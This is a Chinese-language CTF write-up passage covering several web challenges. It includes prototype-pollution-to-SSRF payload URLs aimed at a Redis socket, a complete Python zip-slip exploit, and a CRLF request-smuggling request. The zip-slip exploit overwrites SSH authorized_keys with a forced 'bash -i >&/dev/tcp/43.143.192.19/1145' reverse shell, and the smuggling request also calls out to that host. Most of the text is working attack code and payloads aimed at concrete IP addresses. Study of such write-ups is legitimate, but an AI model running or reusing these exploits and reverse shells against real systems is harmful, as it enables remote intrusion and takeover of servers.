经过调试可知，正常情况下，就是让 obj 的对象增加一对 key:value
当第二个参数有。的时候，. 前面的内容记作 key1，. 后面的内容记作 key2。而后递归调用，
obj 对象中的 key1 对象增加一个键值对 key2:value。
如果说 key 替换成 **proto**.x1, 就会造成 obj 的__proto__的值发生改变。达成一个原型链污染。

## check 路由

```java
http.get(options, (response) => {
        if (response.statusCode !== 200) {
            let responseData = {
                success : false,
                message : 'Target url status code :'+response.statusCode,
            }
            return res.json(responseData);
        }
        mergeObjects(liveUrls,validUrls,hostname);
        console.log(`Added ${hostname} to liveUrls array.`);

        let resData = '';
        response.on('data', (chunk) => {
            resData += chunk;
        });

        response.on('end', () => {
            let responseData = {
                success : true,
                message : resData
            };
            return res.json(responseData);
        });

    }).on('error', (error) => {
        let responseData = {
            success : false,
            message : error.message
        }
        return res.json(responseData);
    });
```

这里发起请求，可以打一个 ssrf

```java
SET IsAdminSession HTTP/1.1
```

打一个这个命令，
总结一下，import 污染 SET 方法和 hostname，
check 路由触发，

```java
/api/server/import/?__proto__.method=SET&__proto__.socketPath=/run/redis/redis.sock&hostname=0.0.0.0
/api/server/check?hostname=0.0.0.0&path=IsAdminSession
```

## flag 路由

/api/sever/getflag

![微信截图_20230710144307.png](https://cdn.nlark.com/yuque/0/2023/png/34502958/1688971412379-410e4f92-e0c4-4088-ab91-17abf68eab04.png#averageHue=%23fdfdfd&clientId=u5a11cd5c-5610-4&from=paste&height=158&id=u4e40bb2d&originHeight=197&originWidth=1089&originalType=binary&ratio=1.25&rotation=0&showTitle=false&size=3467&status=done&style=none&taskId=u626847ac-90fe-4453-a14b-91c67246c32&title=&width=871.2)

复现，编的 flag。

# SycServer

```java
func main() {
	router := gin.Default()
	router.POST("/file-unarchiver", fileUnarchiver)
	router.GET("/", funkYou)
	router.GET("/readir", readir)
	router.GET("/admin", admin)
	router.GET("/readfile", readfile)
	router.Run("0.0.0.0:8888")
}
```

根路由啥的不解释，

## readfile 路由

```java
func readfile(c *gin.Context) {
	filename := c.Query("file")
	file, err := os.Open(filename)
	if err != nil {
		fmt.Sprintln("Failed to open file")
		return
	}
	defer file.Close()
	// 读取⽂件内容
	data := make([]byte, 1024)
	count, err := file.Read(data)//data读取的文件数据，并返回长度。
	if err != nil {
		c.String(http.StatusOK, "Failed to read file")
		return
	}
	// 输出⽂件内容
	c.String(http.StatusOK, string(data[:count]))
}
```

flag400 权限，没法直接读。

## file-unachive

```java
func fileUnarchiver(c *gin.Context) {
	//接受并保存⽂件
	file, err := c.FormFile("file")
	if err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": err.Error()})
		return
	}
	filename := filepath.Base(file.Filename)
	//将⽂件保存到服务器本地
	if err := c.SaveUploadedFile(file, "./"+filename); err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	z := archiver.Zip{
		MkdirAll:               true,
		SelectiveCompression:   true,
		ContinueOnError:        false,
		OverwriteExisting:      true,
		ImplicitTopLevelFolder: false,
	}
	//解压⽂件到tmp⽬录,
	err = z.Unarchive(filename, "/tmp")
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	//删除压缩包⽂件
	err = os.Remove(filename)
	if err != nil {
		log.Printf("failed to delete file '%s'\n", filename)
	}
}
```

该路由上传文件，，并会对上传的文件进行一个解压操作，解压到 tmp 下。

## admin 路由

```java
func admin(c *gin.Context) {
	key, err := ioutil.ReadFile("/home/vanzy/.ssh/id_rsa")
	if err != nil {
		panic(err)
	}
	// Create signer from private key
	signer, err := ssh.ParsePrivateKey(key)
	if err != nil {
		panic(err)
	}
	// SSH server configuration
	config := &ssh.ClientConfig{
		User: "vanzy",
		Auth: []ssh.AuthMethod{
			ssh.PublicKeys(signer),
		},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
	}
	// Connect to SSH server
	conn, err := ssh.Dial("tcp", "localhost:2221", config)
	if err != nil {
		panic(err)
	}
	defer conn.Close()
	// Create a new SSH session
	session, err := conn.NewSession()
	if err != nil {
		panic(err)
	}
	defer session.Close()
	// Run a command on the SSH server
	out, err := session.Output("ls")
	if err != nil {
		panic(err)
	}
	fmt.Println(string(out))
}
```

于是想办法拿到密钥并进行覆盖

```java
import zipfile
import requests
pub = requests.get('http://localhost:8888/readfile?file=/home/vanzy/.ssh/id_rsa.pub').text
print(pub)
with open('hh.txt', 'w') as f:
 f.write('command="bash -c \'bash -i >&/dev/tcp/43.143.192.19/1145 0>&1\'" ' + pub)
# the name of the zip file to generate
zf = zipfile.ZipFile('1.zip', 'w')
url = "http://localhost:8888/file-unarchiver"
fname = 'hh.txt'
#destination path of the file
zf.write(fname, '../home/vanzy/.ssh/authorized_keys')

headers = {"Upgrade-Insecure-Requests":"1",
           "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67",
           "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
           "Accept-Encoding":"gzip, deflate",
           "Content-Type":"application/zip"
           }
cookies = {"XDEBUG_SESSION":"PHPSTORM"}
proxies = {"http":"http://127.0.0.1:8080","https":"http://127.0.0.1:8080"}

files = {'file':("1.zip",open("1.zip","rb"),"application/zip")}

res2 = requests.post(url=url,data=files,headers=headers,cookies=cookies,proxies=proxies,files=files)
```

一波文件上传，解压后目录穿越，覆盖 /home/vanzy/.ssh/authorized_keys
整个流程

```java
import zipfile
import requests
pub = requests.get('http://159.138.131.31:8888/readfile?file=/home/vanzy/.ssh/id_rsa.pub').text
print(pub)
with open('hh.txt', 'w') as f:
 f.write('command="bash -c \'bash -i >&/dev/tcp/43.143.192.19/1145 0>&1\'" ' + pub)
# the name of the zip file to generate
zf = zipfile.ZipFile('1.zip', 'w')
url = "http://159.138.131.31:8888/file-unarchiver"
fname = 'hh.txt'
#destination path of the file
zf.write(fname, '../home/vanzy/.ssh/authorized_keys')

headers = {"Upgrade-Insecure-Requests":"1",
           "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67",
           "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
           "Accept-Encoding":"gzip, deflate",
           "Content-Type":"application/zip"
           }
cookies = {"XDEBUG_SESSION":"PHPSTORM"}
proxies = {"http":"http://127.0.0.1:8080","https":"http://127.0.0.1:8080"}

files = {'file':("1.zip",open("1.zip","rb"),"application/zip")}

res2 = requests.post(url=url,data=files,headers=headers,cookies=cookies,proxies=proxies,files=files)
requests.get(url="http://159.138.131.31:8888/admin")
```

# easyChek1n

```java
GET /2023/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0aGET%20/2022.php%3furl%3d43.143.192.19%3a1145/%3fb%3d HTTP/1.1
Host: 115.239.215.75:8082
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,ja;q=0.8
Connection: close
```
